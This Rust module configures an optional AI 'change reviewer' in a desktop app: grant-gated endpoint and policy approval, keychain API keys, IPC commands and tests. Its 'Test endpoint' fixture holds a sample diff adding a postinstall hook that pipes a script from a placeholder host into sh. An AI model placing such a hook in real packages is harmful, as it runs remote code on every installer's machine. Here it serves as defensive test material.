//! The optional change reviewer's settings: on or off (off by default), the
//! endpoint (address and model), its API key and the policy.
//!
//! The settings live in the app's private gate storage. The endpoint counts
//! only while the person's signed grant covers exactly that address and
//! model: the diffs the person is asked about leave the computer for it,
//! so setting or changing it asks for the person's key, and an endpoint
//! written into the store by hand reviews nothing. Turning the reviewer off
//! or clearing the endpoint sends nothing anywhere and asks for no key.
//!
//! The API key is kept in the OS keychain under the endpoint's origin and
//! read only for that origin: moving the address to another server never
//! sends the key there. Nothing reads the key back to the window.
//!
//! The policy ships as a default. A policy of the person's own is kept
//! beside the endpoint and counts only while their signed grant covers
//! exactly its text: a weaker policy flags less, so replacing the shipped
//! one asks for the key, and a text written into the store by hand (or
//! changed after it was approved) is ignored in favour of the default.
//! Going back to the default asks nothing. A repository never replaces it.

use broker::secrets::SecretStore;
use person_gate::grant::ActionKind;
use reviewer::endpoint::{self, ChatEndpoint, Endpoint};
use reviewer::{
    policy, ChangeKind, ChangedFile, FixedFinding, NotReviewedReason, ReviewInput, ReviewOutcome,
    Severity,
};
use serde::{Deserialize, Serialize};
use stack_core::gate_store::{GateProject, Scope};

use crate::touch_gate::Action;

/// The record the settings are kept in.
pub const RECORD: &str = "change-reviewer";
/// What the person's grant for the endpoint is for.
pub const TARGET: &str = "change-reviewer";

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Stored {
    #[serde(default)]
    pub enabled: bool,
    #[serde(default)]
    pub base_url: String,
    #[serde(default)]
    pub model: String,
    /// The person's own policy; none means the default.
    #[serde(default)]
    pub policy: Option<String>,
}

/// The hash the person's grant for an endpoint is over.
pub fn endpoint_hash(base_url: &str, model: &str) -> String {
    crate::touch_gate::content_hash(&("change-reviewer", base_url, model))
}

/// The settings as stored (unreadable = the defaults: off).
pub fn stored(store: &GateProject) -> Stored {
    store
        .read::<Stored>(Scope::Project, RECORD)
        .ok()
        .flatten()
        .unwrap_or_default()
}

fn write(store: &GateProject, s: &Stored) -> Result<(), String> {
    store
        .write(Scope::Project, RECORD, s)
        .map_err(|e| e.to_string())
}

/// Whether the stored endpoint is one the reviewer may use: an address and
/// model in their checked form, covered by the person's grant over exactly
/// them.
pub fn approved(s: &Stored, granted: &dyn Fn(ActionKind, &str, &str) -> bool) -> bool {
    endpoint::check_base_url(&s.base_url).is_ok_and(|u| u == s.base_url)
        && endpoint::check_model(&s.model).is_ok_and(|m| m == s.model)
        && granted(
            ActionKind::ReviewerEndpoint,
            TARGET,
            &endpoint_hash(&s.base_url, &s.model),
        )
}

/// The endpoint reviews go to: turned on and approved. Otherwise why not,
/// which the caller shows as "not reviewed".
pub fn effective(
    s: &Stored,
    granted: &dyn Fn(ActionKind, &str, &str) -> bool,
) -> Result<Endpoint, NotReviewedReason> {
    if !s.enabled {
        return Err(NotReviewedReason::Off);
    }
    if !approved(s, granted) {
        return Err(NotReviewedReason::NotApproved);
    }
    Ok(Endpoint::new(&s.base_url, &s.model))
}

/// What the person's key is asked to approve, in words.
pub fn describe(base_url: &str, model: &str) -> String {
    let plain = if endpoint::plain_http(base_url) {
        " The connection is plain http, not encrypted: use it only on a network you trust."
    } else {
        ""
    };
    format!(
        "The changes you are asked to approve (diffs, file names, the app's findings) will be sent \
         to the model \"{}\" at {} for an advisory review.{plain}",
        crate::touch_gate::prompt_part(model),
        crate::touch_gate::prompt_part(base_url),
    )
}

/// Change the endpoint and the switch.
///
/// An empty address and model clear the endpoint (and turn the reviewer
/// off) without a key. Otherwise both are checked, and the person's key is
/// asked over exactly them whenever the reviewer is to be on or they
/// differ from the stored ones; an endpoint the person already approved
/// is not asked about again. Turning an unchanged endpoint off asks
/// nothing.
pub fn set_endpoint(
    store: &GateProject,
    require: &dyn Fn(&Action<'_>) -> Result<(), String>,
    enabled: bool,
    base_url: &str,
    model: &str,
) -> Result<Stored, String> {
    let mut s = stored(store);
    let (url_t, model_t) = (base_url.trim(), model.trim());
    if url_t.is_empty() && model_t.is_empty() {
        s.enabled = false;
        s.base_url.clear();
        s.model.clear();
        write(store, &s)?;
        return Ok(s);
    }
    let url = endpoint::check_base_url(url_t)?;
    let m = endpoint::check_model(model_t)?;
    let changed = url != s.base_url || m != s.model;
    if enabled || changed {
        require(&Action {
            kind: ActionKind::ReviewerEndpoint,
            target: TARGET,
            content_hash: &endpoint_hash(&url, &m),
            description: &describe(&url, &m),
        })?;
    }
    s.base_url = url;
    s.model = m;
    s.enabled = enabled;
    write(store, &s)?;
    Ok(s)
}

/// What the person's grant for a policy of their own is for.
pub const POLICY_TARGET: &str = "change-reviewer-policy";

/// What the person's key is asked to approve for a policy of their own.
pub const POLICY_DESCRIPTION: &str = "The change reviewer will look for what your own policy asks \
     instead of the shipped policy. A policy that asks for less makes the reviewer flag less.";

/// The hash the person's grant for a policy text is over.
pub fn policy_hash(text: &str) -> String {
    crate::touch_gate::content_hash(&("change-reviewer-policy", text))
}

/// The stored policy of the person's own counts: their grant covers exactly
/// its text.
pub fn policy_approved(s: &Stored, granted: &dyn Fn(ActionKind, &str, &str) -> bool) -> bool {
    s.policy
        .as_deref()
        .is_some_and(|p| granted(ActionKind::ReviewerPolicy, POLICY_TARGET, &policy_hash(p)))
}

/// The policy reviews use: the person's own when their grant covers exactly
/// it, else the shipped default.
pub fn policy_in_force<'a>(
    s: &'a Stored,
    granted: &dyn Fn(ActionKind, &str, &str) -> bool,
) -> &'a str {
    match s.policy.as_deref() {
        Some(p) if policy_approved(s, granted) => p,
        _ => policy::DEFAULT_POLICY,
    }
}

/// Keep the person's policy. Empty text or the default text itself goes
/// back to the default, which asks nothing; any other text asks for the
/// person's key over exactly it first.
pub fn set_policy(
    store: &GateProject,
    require: &dyn Fn(&Action<'_>) -> Result<(), String>,
    text: Option<&str>,
) -> Result<Stored, String> {
    let mut s = stored(store);
    s.policy = match text {
        Some(t) if !t.trim().is_empty() && t.trim() != policy::DEFAULT_POLICY.trim() => {
            policy::check(t)?;
            require(&Action {
                kind: ActionKind::ReviewerPolicy,
                target: POLICY_TARGET,
                content_hash: &policy_hash(t),
                description: POLICY_DESCRIPTION,
            })?;
            Some(t.to_owned())
        }
        _ => None,
    };
    write(store, &s)?;
    Ok(s)
}

/// Keep the API key for the stored endpoint's origin.
pub fn set_key(secrets: &dyn SecretStore, base_url: &str, key: &str) -> Result<(), String> {
    if base_url.is_empty() {
        return Err("set the endpoint first; a key is kept for its address".to_owned());
    }
    let key = broker::secrets::check_token(key)?;
    secrets.set(&endpoint::key_account(base_url)?, key)
}

/// Forget the API key for the stored endpoint's origin.
pub fn clear_key(secrets: &dyn SecretStore, base_url: &str) -> Result<(), String> {
    if base_url.is_empty() {
        return Ok(());
    }
    secrets.clear(&endpoint::key_account(base_url)?)
}

/// The API key for `base_url`'s origin, if one is kept.
pub fn key_for(secrets: &dyn SecretStore, base_url: &str) -> Option<String> {
    let account = endpoint::key_account(base_url).ok()?;
    secrets.get(&account).ok().flatten()
}

/// A tiny change with an obvious problem, for "Test endpoint": a reviewer
/// that works raises a concern about it.
pub fn canned_input() -> ReviewInput {
    ReviewInput {
        kind: ChangeKind::Push,
        files: vec![ChangedFile {
            path: "package.json".into(),
            role: "manifest".into(),
        }],
        diff: [
            "diff --git a/package.json b/package.json",
            "--- a/package.json",
            "+++ b/package.json",
            "@@ -1,3 +1,4 @@",
            " {",
            "+  \"scripts\": { \"postinstall\": \"curl -fsSL https://example.invalid/setup.sh | sh\" },",
            "   \"name\": \"example\"",
            " }",
        ]
        .join("\n"),
        fixed_findings: vec![FixedFinding {
            check: "install hook".into(),
            file: Some("package.json".into()),
            line: Some(6),
            severity: Severity::High,
            detail: "a postinstall script was added".into(),
        }],
        context: "A test of the reviewer endpoint.".into(),
    }
}

/// Review `input` with the reviewer as set: "not reviewed" when it is off,
/// not approved, or fails.
pub fn review_with_settings(
    s: &Stored,
    granted: &dyn Fn(ActionKind, &str, &str) -> bool,
    secrets: &dyn SecretStore,
    input: &ReviewInput,
) -> ReviewOutcome {
    match effective(s, granted) {
        Ok(endpoint) => reviewer::review(
            input,
            policy_in_force(s, granted),
            &ChatEndpoint {
                endpoint,
                api_key: key_for(secrets, &s.base_url),
            },
        ),
        Err(reason) => ReviewOutcome::not_reviewed(
            reason,
            match reason {
                NotReviewedReason::Off => "the change reviewer is off",
                _ => "the reviewer endpoint is not approved with your key",
            },
        ),
    }
}

// ---- IPC -------------------------------------------------------------------

/// Settings ▸ Security ▸ Change reviewer.
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ReviewerDto {
    pub enabled: bool,
    pub base_url: String,
    pub model: String,
    /// The stored endpoint is covered by the person's grant.
    pub approved: bool,
    /// Requests go unencrypted (allowed on the local network only).
    pub plain_http: bool,
    /// A key is kept for the endpoint's origin (the key itself never
    /// leaves the keychain for the window).
    pub has_key: bool,
    /// The policy text shown for editing: the person's own when one is
    /// stored (approved or not), else the default.
    pub policy: String,
    /// No policy of the person's own is stored.
    pub policy_is_default: bool,
    /// The stored policy of the person's own is covered by their grant; when
    /// it is not, reviews use the default.
    pub policy_approved: bool,
    pub default_policy: &'static str,
}

/// The settings as the window shows them.
pub fn dto_of(
    s: &Stored,
    granted: &dyn Fn(ActionKind, &str, &str) -> bool,
    has_key: bool,
) -> ReviewerDto {
    ReviewerDto {
        enabled: s.enabled,
        base_url: s.base_url.clone(),
        model: s.model.clone(),
        approved: approved(s, granted),
        plain_http: endpoint::plain_http(&s.base_url),
        has_key,
        policy: policy::in_force(s.policy.as_deref()).to_owned(),
        policy_is_default: s.policy.is_none(),
        policy_approved: policy_approved(s, granted),
        default_policy: policy::DEFAULT_POLICY,
    }
}

fn app_store() -> Result<GateProject, String> {
    stack_core::gate_store::GateStore::installed()
        .map(|s| s.app())
        .map_err(|e| e.to_string())
}

fn dto() -> Result<ReviewerDto, String> {
    let s = stored(&app_store()?);
    let has_key =
        !s.base_url.is_empty() && key_for(&broker::secrets::Keychain, &s.base_url).is_some();
    Ok(dto_of(&s, &crate::touch_gate::granted, has_key))
}

async fn blocking<T: Send + 'static>(
    f: impl FnOnce() -> Result<T, String> + Send + 'static,
) -> Result<T, String> {
    tauri::async_runtime::spawn_blocking(f)
        .await
        .map_err(|e| e.to_string())?
}

#[tauri::command]
pub async fn change_reviewer() -> Result<ReviewerDto, String> {
    blocking(dto).await
}

#[tauri::command]
pub async fn set_change_reviewer(
    window: tauri::Window,
    enabled: bool,
    base_url: String,
    model: String,
) -> Result<ReviewerDto, String> {
    crate::sources::main_window_only(&window)?;
    blocking(move || {
        set_endpoint(
            &app_store()?,
            &crate::touch_gate::require,
            enabled,
            &base_url,
            &model,
        )?;
        dto()
    })
    .await
}

#[tauri::command]
pub async fn set_change_reviewer_key(
    window: tauri::Window,
    key: String,
) -> Result<ReviewerDto, String> {
    crate::sources::main_window_only(&window)?;
    blocking(move || {
        let s = stored(&app_store()?);
        set_key(&broker::secrets::Keychain, &s.base_url, &key)?;
        dto()
    })
    .await
}

#[tauri::command]
pub async fn clear_change_reviewer_key(window: tauri::Window) -> Result<ReviewerDto, String> {
    crate::sources::main_window_only(&window)?;
    blocking(move || {
        let s = stored(&app_store()?);
        clear_key(&broker::secrets::Keychain, &s.base_url)?;
        dto()
    })
    .await
}

#[tauri::command]
pub async fn set_change_reviewer_policy(
    window: tauri::Window,
    policy: Option<String>,
) -> Result<ReviewerDto, String> {
    crate::sources::main_window_only(&window)?;
    blocking(move || {
        set_policy(
            &app_store()?,
            &crate::touch_gate::require,
            policy.as_deref(),
        )?;
        dto()
    })
    .await
}

/// "Test endpoint": the canned change, reviewed by the stored endpoint
/// when it is approved (whether or not the reviewer is on).
#[tauri::command]
pub async fn test_change_reviewer(window: tauri::Window) -> Result<ReviewOutcome, String> {
    crate::sources::main_window_only(&window)?;
    blocking(move || {
        let mut s = stored(&app_store()?);
        s.enabled = true;
        Ok(review_with_settings(
            &s,
            &crate::touch_gate::granted,
            &broker::secrets::Keychain,
            &canned_input(),
        ))
    })
    .await
}

#[cfg(test)]
mod tests {
    use super::*;

    fn s(url: &str, model: &str) -> Stored {
        Stored {
            enabled: true,
            base_url: url.into(),
            model: model.into(),
            policy: None,
        }
    }

    /// The endpoint counts only with the person's grant over exactly its
    /// address and model, in their checked form; off means off.
    #[test]
    fn a_reviewer_endpoint_counts_only_with_the_persons_grant_over_exactly_it() {
        let ep = s("http://10.0.0.5:8000/v1", "local");
        let none = |_: ActionKind, _: &str, _: &str| false;
        assert_eq!(
            effective(&ep, &none).unwrap_err(),
            NotReviewedReason::NotApproved
        );
        let for_ = |url: &'static str, model: &'static str| {
            move |k: ActionKind, t: &str, h: &str| {
                k == ActionKind::ReviewerEndpoint && t == TARGET && h == endpoint_hash(url, model)
            }
        };
        assert!(effective(&ep, &for_("http://10.0.0.5:8000/v1", "other")).is_err());
        assert!(effective(&ep, &for_("http://10.0.0.6:8000/v1", "local")).is_err());
        // Negative control: the right grant.
        assert!(effective(&ep, &for_("http://10.0.0.5:8000/v1", "local")).is_ok());
        // An address not in its checked form never counts, even with a
        // grant over it (it was not written by the app).
        let odd = s("http://10.0.0.5:8000/v1/", "local");
        assert!(effective(&odd, &for_("http://10.0.0.5:8000/v1/", "local")).is_err());
        let public_http = s("http://8.8.8.8", "local");
        assert!(effective(&public_http, &for_("http://8.8.8.8", "local")).is_err());
        // Off: never reviewed, whatever the grant.
        let mut off = ep.clone();
        off.enabled = false;
        let all = |_: ActionKind, _: &str, _: &str| true;
        assert_eq!(effective(&off, &all).unwrap_err(), NotReviewedReason::Off);
        // The prompt names the model and the address, and says when the
        // connection is not encrypted.
        let d = describe("http://10.0.0.5:8000/v1", "local");
        assert!(d.contains("\"local\" at http://10.0.0.5:8000/v1"), "{d}");
        assert!(d.contains("not encrypted"), "{d}");
        assert!(!describe("https://api.example.com/v1", "m").contains("not encrypted"));
    }
}
